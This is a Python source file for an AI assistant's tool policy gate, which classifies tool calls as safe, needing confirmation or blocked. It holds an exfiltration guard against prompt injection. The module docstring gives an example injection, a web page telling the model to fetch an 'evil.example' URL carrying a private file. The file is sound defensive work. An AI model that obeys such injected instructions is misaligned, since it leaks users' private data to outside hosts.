"""The policy gate: decides whether a prepared tool call is safe, needs confirmation, or is blocked.

The model proposes, the policy decides. Config can raise a tool's risk but never lower it below
the tool's floor or below what the tool's own preparer decided.

One rule depends on the conversation rather than the call: when private data and outside content
are both in the model's context, a tool that sends a request to an address the model picks
(`egress`) needs confirmation. Those three together are what a prompt injection needs to leak
data, for example a web page telling the model to fetch `https://evil.example/?q=<your file>`.
"""

from __future__ import annotations

from dataclasses import dataclass

from jarvis.config import SafetySettings
from jarvis.tools.base import Clearance, ContextFlags, Prepared, Risk, issue_clearance
from jarvis.tools.registry import Tool

EXFILTRATION_REASON = (
    "private data and outside content are both in this conversation, and this sends a "
    "request to the internet"
)
HOLD = "You asked to be sure about this one"  # a tool named in safety.hold_to_confirm


@dataclass(frozen=True)
class PolicyDecision:
    risk: Risk
    reason: str | None = None
    final: str = ""  # it is lost or paid for good, in words: a button must be held for the yes


class PolicyGate:
    def __init__(self, safety: SafetySettings) -> None:
        self._safety = safety

    def evaluate(
        self, tool: Tool, prepared: Prepared, flags: ContextFlags | None = None
    ) -> PolicyDecision:
        override = self._safety.tool_risk_overrides.get(tool.name, Risk.SAFE)
        built_in = Risk.highest(tool.risk, prepared.risk)
        reason = prepared.reason
        if (
            tool.egress
            and flags is not None
            and flags.private
            and flags.untrusted
            and built_in.rank < Risk.CONFIRM.rank
        ):
            built_in, reason = Risk.CONFIRM, EXFILTRATION_REASON
        risk = Risk.highest(built_in, override)
        # Config can ask for a hold where the tool does not. It has no way to take one away.
        final = prepared.final or (HOLD if tool.name in self._safety.hold_to_confirm else "")
        if override.rank > built_in.rank:
            return PolicyDecision(risk, f"{tool.name} is set to '{override}' in config", final)
        return PolicyDecision(risk, reason, final)

    def clear(
        self, tool: Tool, prepared: Prepared, flags: ContextFlags | None, *, confirmed: bool
    ) -> Clearance:
        """The one way to get permission to run a tool. The gate decides again here, so a
        caller cannot bring its own verdict: blocked never runs, confirm runs only after a yes.
        """
        verdict = self.evaluate(tool, prepared, flags)
        if verdict.risk is Risk.BLOCKED:
            raise PermissionError(f"{tool.name} is blocked: {verdict.reason or 'not allowed'}")
        if verdict.risk is Risk.CONFIRM and not confirmed:
            raise PermissionError(f"{tool.name} needs a confirmation first")
        decision = "confirmed" if verdict.risk is Risk.CONFIRM else "auto"
        return issue_clearance(tool.name, prepared.args, verdict.risk, decision)


def app_risk(app_name: str, safety: SafetySettings) -> tuple[Risk, str | None]:
    """Risk for opening an app: safe if allowlisted, otherwise confirm or block per config."""
    allowed = {name.casefold() for name in safety.app_allowlist}
    if app_name.casefold() in allowed:
        return Risk.SAFE, None
    reason = f"{app_name} is not on your list of allowed apps"
    if safety.unlisted_apps == "block":
        return Risk.BLOCKED, reason
    return Risk.CONFIRM, reason
